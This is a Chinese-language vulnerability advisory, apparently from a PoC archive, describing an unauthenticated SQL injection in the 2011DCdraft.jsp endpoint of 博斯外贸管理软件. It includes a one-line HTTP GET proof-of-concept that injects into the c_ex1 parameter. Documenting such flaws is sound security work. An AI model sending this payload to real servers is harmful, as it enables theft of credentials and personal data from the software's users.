---
title: 博斯外贸管理软件 2011DCdraft.jsp 存在SQL注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: 博斯外贸管理软件
published: '2025-11-05'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10313.html
biupoc_url: https://poc.biu.life/ti/sbE16xw1qJ8NHT9rBJuQWR5CrizvQ19n5tjlTbtQFvHJJyOaDOPX2sYWUy5_Xig2lCGP7qHvJhNtBigmIlQ5cRGrtLrmnh-Aag5tSEbjZ4s7-6yE8g2Iu-c
references:
- https://www.ddpoc.com/DVB-2025-10313.html
- https://www.wlaqsys.com/archives/12735
- https://www.gm7.org/archives/21339
- https://xvi.vulbox.com/detail/1988801097900363776
- https://ddpoc.com/DVB-2025-10313.html
---

# 博斯外贸管理软件 2011DCdraft.jsp 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sbE16xw1qJ8NHT9rBJuQWR5CrizvQ19n5tjlTbtQFvHJJyOaDOPX2sYWUy5_Xig2lCGP7qHvJhNtBigmIlQ5cRGrtLrmnh-Aag5tSEbjZ4s7-6yE8g2Iu-c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：博斯外贸管理软件
- **收录日期**：2025-11-05
- **PoC 状态**：Public

## 描述

博斯外贸管理软件 2011DCdraft.jsp接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /crm/module/2011DCdraft.jsp?c_ex1=1'and+1=@version-- HTTP/1.1
```

独立文件：[`pocs/2025/2025_博斯外贸管理软件-2011dcdraft-jsp-存在sql注入漏洞.http`](../../pocs/2025/2025_博斯外贸管理软件-2011dcdraft-jsp-存在sql注入漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10313.html
- https://www.wlaqsys.com/archives/12735
- https://www.gm7.org/archives/21339
- https://xvi.vulbox.com/detail/1988801097900363776
- https://ddpoc.com/DVB-2025-10313.html
